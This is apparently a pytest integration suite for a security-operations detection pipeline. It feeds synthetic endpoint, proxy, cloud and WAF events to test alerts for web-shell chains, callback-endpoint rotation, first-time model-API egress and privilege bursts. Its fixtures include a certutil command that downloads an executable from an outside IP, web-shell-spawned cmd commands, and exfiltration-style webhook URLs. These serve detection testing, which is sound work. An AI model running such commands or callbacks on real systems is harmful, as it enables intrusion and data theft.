"""What an agent does once it is in, against a real Redis, through the real worker.

Each event is the dict the named connector's `normalize()` returns, inside the
envelope ingest publishes, so the field names under test are the ones the
connectors emit rather than ones chosen to suit the watches.

Run locally:

    redis-server --port 56379 --daemonize yes
    AISOC_TEST_REDIS=redis://127.0.0.1:56379/0 pytest tests/integration/test_agentic_behaviours_live.py
"""

from __future__ import annotations

import json
import os
import time
import uuid
from datetime import UTC, datetime, timedelta
from typing import Any

import pytest
import pytest_asyncio
from app.models.alert import AlertSeverity, IncidentSummary, RawAlert
from app.services.agentic_behaviours import AgenticBehaviours
from app.services.agentic_tempo import AgenticTempoTracker
from app.services.detection_engine import DetectionEngine
from app.services.fusion_engine import FusionEngine
from app.services.weak_signals import WeakSignalAggregator
from app.workers.consumer import FusionWorker

from tests.kafka_doubles import TwoStageProducer

URL = os.getenv("AISOC_TEST_REDIS", "").strip()
pytestmark = [
    pytest.mark.skipif(not URL, reason="set AISOC_TEST_REDIS=redis://host:port/db to run the live proof"),
    pytest.mark.asyncio,
]

TENANT = "33333333-3333-3333-3333-333333333333"
START = datetime(2026, 12, 20, 10, 0, 0, tzinfo=UTC)


def _iso(seconds: float) -> str:
    return (START + timedelta(seconds=seconds)).isoformat().replace("+00:00", "Z")


@pytest_asyncio.fixture
async def redis():  # noqa: ANN201
    aioredis = pytest.importorskip("redis.asyncio")
    client = aioredis.from_url(URL, decode_responses=True)
    await client.flushdb()
    yield client
    await client.aclose()


class _NullDedup:
    async def is_duplicate(self, _alert):  # noqa: ANN001, ANN202
        return False, None

    async def register(self, _alert):  # noqa: ANN001, ANN202
        return None


class _NullCorrelator:
    async def correlate(self, alert):  # noqa: ANN001, ANN202
        return False, IncidentSummary(id=uuid.uuid4(), tenant_id=alert.tenant_id, title="t", severity=alert.severity)


def _envelope(normalized: dict[str, Any]) -> dict[str, Any]:
    return {
        "tenant_id": TENANT,
        "ocsf_event": {"tenant_uid": TENANT, "time": datetime.now(UTC).isoformat(), "raw_data": json.dumps(normalized)},
    }


def _sysmon(seconds: float, event_id: int, *, host: str = "WEB-01", **data: str) -> dict[str, Any]:
    """What `windows_event.normalize()` returns for a Sysmon record."""
    system = {
        "EventID": event_id,
        "Channel": "Microsoft-Windows-Sysmon/Operational",
        "Computer": host,
        "TimeCreated": {"SystemTime": _iso(seconds)},
    }
    raw = {"System": system, "EventData": data}
    lifted = {**system, **data, **raw}
    return _envelope(
        {
            "source": "windows_event",
            "category": "endpoint",
            "severity": "info",
            "title": f"Windows Microsoft-Windows-Sysmon/Operational EventID {event_id}",
            "hostname": host,
            "process_name": data.get("Image"),
            "event_type": f"windows.microsoft-windows-sysmon/operational.{event_id}",
            "created_at": system["TimeCreated"],
            "raw_event": lifted,
        }
    )


def _umbrella(seconds: float, url: str, *, host: str = "10.0.4.20") -> dict[str, Any]:
    """What `cisco_umbrella.normalize()` returns for a proxy record."""
    raw = {
        "url": url,
        "domain": url.split("/")[2] if "://" in url else url,
        "internalIp": host,
        "verdict": "allowed",
        "timestamp": _iso(seconds),
    }
    return _envelope(
        {
            "source": "cisco_umbrella",
            "category": "network",
            "severity": "info",
            "title": f"Umbrella allowed: {raw['domain']}",
            "alert_id": str(seconds),
            "host": host,
            "raw_event": raw,
            "http_url": url,
        }
    )


def _cloudtrail(seconds: float, event_name: str, *, user: str = "deploy-bot") -> dict[str, Any]:
    """What `aws_cloudtrail.normalize()` returns, reduced to what is read."""
    return _envelope(
        {
            "source": "aws_cloudtrail",
            "category": "cloud",
            "title": event_name,
            "event_name": event_name,
            "event_source": "iam.amazonaws.com",
            "user_name": user,
            "src_ip": "198.51.100.23",
            "created_at": _iso(seconds),
            "raw_event": {"EventName": event_name, "Username": user, "EventTime": _iso(seconds)},
        }
    )


class _Harness:
    def __init__(self, redis: Any) -> None:
        self.redis = redis
        self.engine = FusionEngine(_NullDedup(), _NullCorrelator())  # type: ignore[arg-type]
        self.alerts: list[RawAlert] = []
        original = self.engine.process

        async def capture(alert: RawAlert) -> Any:
            self.alerts.append(alert)
            return await original(alert)

        self.engine.process = capture  # type: ignore[method-assign]
        self.worker = FusionWorker(
            self.engine,
            detector=DetectionEngine(rules=[]),
            agentic_tempo=AgenticTempoTracker(redis),
            agentic_behaviours=AgenticBehaviours(redis),
            weak_signals=WeakSignalAggregator(redis),
        )
        self.worker._producer = TwoStageProducer()  # noqa: SLF001 - the canonical producer double
        self._offset = 0

    async def send(self, message: dict[str, Any]) -> None:
        self._offset += 1
        await self.worker._process_message(message, "aisoc.raw_events", 0, self._offset)

    def by_rule(self, rule_id: str) -> list[RawAlert]:
        return [a for a in self.alerts if a.rule_id == rule_id]


# ── Web shell upgrade chain ──────────────────────────────────────────────────


async def test_a_web_shell_written_run_and_upgraded_is_one_chain(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(
        _sysmon(0, 11, Image="C:\\Windows\\System32\\inetsrv\\w3wp.exe", TargetFilename="C:\\inetpub\\wwwroot\\uploads\\x8Kq2vLm4Zr.aspx")
    )
    assert h.by_rule("agentic-web-shell-chain") == []
    await h.send(
        _sysmon(
            240,
            1,
            ParentImage="C:\\Windows\\System32\\inetsrv\\w3wp.exe",
            Image="C:\\Windows\\System32\\cmd.exe",
            CommandLine="cmd.exe /c whoami",
        )
    )
    two = h.by_rule("agentic-web-shell-chain")
    assert len(two) == 1 and two[0].severity == AlertSeverity.HIGH
    assert two[0].hostname == "web-01" and "T1505.003" in two[0].mitre_techniques
    await h.send(
        _sysmon(
            300,
            1,
            ParentImage="C:\\Windows\\System32\\cmd.exe",
            Image="C:\\Windows\\System32\\certutil.exe",
            CommandLine="certutil.exe -urlcache -split -f http://203.0.113.50/a.exe C:\\Windows\\Temp\\a.exe",
        )
    )
    three = h.by_rule("agentic-web-shell-chain")
    assert len(three) == 2 and three[1].severity == AlertSeverity.CRITICAL
    assert three[1].event_time == START + timedelta(seconds=300)
    assert "x8Kq2vLm4Zr.aspx" in three[1].description and "certutil" in three[1].description
    # Repeats do not re-fire at the same level.
    await h.send(_sysmon(320, 1, ParentImage="C:\\Windows\\System32\\inetsrv\\w3wp.exe", Image="C:\\Windows\\System32\\cmd.exe"))
    assert len(h.by_rule("agentic-web-shell-chain")) == 2


async def test_a_shell_before_any_script_is_not_a_chain(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(_sysmon(0, 1, ParentImage="C:\\Windows\\System32\\inetsrv\\w3wp.exe", Image="C:\\Windows\\System32\\cmd.exe"))
    await h.send(_sysmon(60, 11, Image="C:\\Windows\\System32\\inetsrv\\w3wp.exe", TargetFilename="C:\\inetpub\\wwwroot\\a.aspx"))
    assert h.by_rule("agentic-web-shell-chain") == []


async def test_a_script_and_an_install_with_no_shell_between_are_not_a_chain(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(_sysmon(0, 11, Image="C:\\Windows\\System32\\inetsrv\\w3wp.exe", TargetFilename="C:\\inetpub\\wwwroot\\a.aspx"))
    await h.send(
        _sysmon(
            60, 1, ParentImage="C:\\Windows\\explorer.exe", Image="C:\\Python312\\python.exe", CommandLine="python -m pip install requests"
        )
    )
    assert h.by_rule("agentic-web-shell-chain") == []


async def test_stages_on_two_hosts_do_not_join(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(
        _sysmon(0, 11, host="WEB-01", Image="C:\\Windows\\System32\\inetsrv\\w3wp.exe", TargetFilename="C:\\inetpub\\wwwroot\\a.aspx")
    )
    await h.send(
        _sysmon(60, 1, host="WEB-02", ParentImage="C:\\Windows\\System32\\inetsrv\\w3wp.exe", Image="C:\\Windows\\System32\\cmd.exe")
    )
    assert h.by_rule("agentic-web-shell-chain") == []


# ── Rotating webhook and callback endpoints ──────────────────────────────────


async def test_three_capture_endpoints_from_one_source(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(_umbrella(0, "https://webhook.site/3f1a0c2e-1111-4a5b-9c8d-000000000001"))
    await h.send(_umbrella(30, "https://webhook.site/3f1a0c2e-1111-4a5b-9c8d-000000000001"))  # same endpoint again
    await h.send(_umbrella(60, "https://abcd1234.oast.fun/x"))
    assert h.by_rule("agentic-callback-rotation") == []
    await h.send(_umbrella(90, "https://discord.com/api/webhooks/1188/AbCdEf"))
    alerts = h.by_rule("agentic-callback-rotation")
    assert len(alerts) == 1 and alerts[0].severity == AlertSeverity.HIGH
    assert "webhook.site/3f1a0c2e-1111-4a5b-9c8d-000000000001" in alerts[0].description
    assert alerts[0].mitre_techniques == ["T1567.004", "T1102"]
    await h.send(_umbrella(100, "https://other.ngrok-free.app/"))
    assert len(h.by_rule("agentic-callback-rotation")) == 1


async def test_ordinary_webhooks_and_spread_out_calls_are_not_rotation(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(_umbrella(0, "https://hooks.slack.com/services/T0/B0/x"))
    await h.send(_umbrella(10, "https://discord.com/channels/1/2"))  # not a webhook path
    await h.send(_umbrella(20, "https://webhook.site/a"))
    await h.send(_umbrella(2000, "https://webhook.site/b"))  # outside the window
    await h.send(_umbrella(4000, "https://webhook.site/c"))
    assert h.by_rule("agentic-callback-rotation") == []


# ── A model API the source has never called ─────────────────────────────────


async def test_an_established_source_calling_a_model_api_for_the_first_time(redis: Any) -> None:
    h = _Harness(redis)
    known = time.time() - 3 * 86400
    await redis.set(f"aisoc:agb:llm:src:{TENANT}:host:10.0.4.20", str(known))
    await h.send(_umbrella(0, "https://api.deepseek.com/chat/completions"))
    alerts = h.by_rule("agentic-llm-egress-first")
    assert len(alerts) == 1
    assert "DeepSeek" in alerts[0].title and alerts[0].severity == AlertSeverity.MEDIUM
    assert alerts[0].mitre_techniques == ["T1102", "T1071.001"]
    await h.send(_umbrella(60, "https://api.deepseek.com/chat/completions"))
    assert len(h.by_rule("agentic-llm-egress-first")) == 1  # once per source and provider


async def test_a_source_fusion_has_only_just_met_is_not_news(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(_umbrella(0, "https://api.anthropic.com/v1/messages", host="10.0.9.9"))
    assert h.by_rule("agentic-llm-egress-first") == []


async def test_a_chat_front_end_is_not_a_model_api_call(redis: Any) -> None:
    h = _Harness(redis)
    await redis.set(f"aisoc:agb:llm:src:{TENANT}:host:10.0.4.20", str(time.time() - 3 * 86400))
    await h.send(_umbrella(0, "https://chat.mistral.ai/chat/123"))
    assert h.by_rule("agentic-llm-egress-first") == []


# ── One identity: credentials and privileges in a burst ──────────────────────


async def test_an_access_key_and_an_attached_policy_by_one_identity(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(_cloudtrail(0, "CreateAccessKey"))
    assert h.by_rule("weak-signal-credential-and-privilege") == []
    await h.send(_cloudtrail(120, "AttachUserPolicy"))
    alerts = h.by_rule("weak-signal-credential-and-privilege")
    assert len(alerts) == 1
    assert alerts[0].mitre_techniques == ["T1098", "T1098.001", "T1098.003"]
    assert alerts[0].title.endswith("deploy-bot")


async def test_two_identities_do_not_pair(redis: Any) -> None:
    h = _Harness(redis)
    await h.send(_cloudtrail(0, "CreateAccessKey", user="alice"))
    await h.send(_cloudtrail(60, "AttachUserPolicy", user="bob"))
    assert h.by_rule("weak-signal-credential-and-privilege") == []


# ── Tempo: marker names and a switch of client ───────────────────────────────


def _waf(seconds: float, path: str, ua: str) -> dict[str, Any]:
    row = {
        "action": "log",
        "clientIP": "203.0.113.77",
        "clientRequestHTTPHost": "shop.example.com",
        "clientRequestPath": path,
        "datetime": _iso(seconds),
        "userAgent": ua,
    }
    return _envelope({"source": "cloudflare_zt", "src_ip": "203.0.113.77", "raw_event": row, "created_at": row["datetime"]})


async def test_marker_names_and_a_client_switch_are_recorded_but_do_not_make_an_agent(redis: Any) -> None:
    h = _Harness(redis)
    tracker = h.worker._agentic_tempo  # noqa: SLF001
    assert tracker is not None
    for n, name in enumerate(("x8Kq2vLm4Zr", "Pq7Rt3Zx9Wm", "q8k2vlm4zr7p1x9c3b5n")):
        await h.send(_waf(n * 40, f"/{name}.php", "python-requests/2.32"))
    await h.send(_waf(200, "/index.php", "Mozilla/5.0 HeadlessChrome/131"))
    state = await tracker.actor_for_address(TENANT, "203.0.113.77")
    assert state is not None
    kinds = {s.kind for s in state.signals}
    assert {"random_marker_names", "client_shift"} <= kinds
    marker = next(s for s in state.signals if s.kind == "random_marker_names")
    assert "naming drifted" in marker.detail
    assert state.mode == "automated"
    assert h.by_rule("agentic-tempo") == []
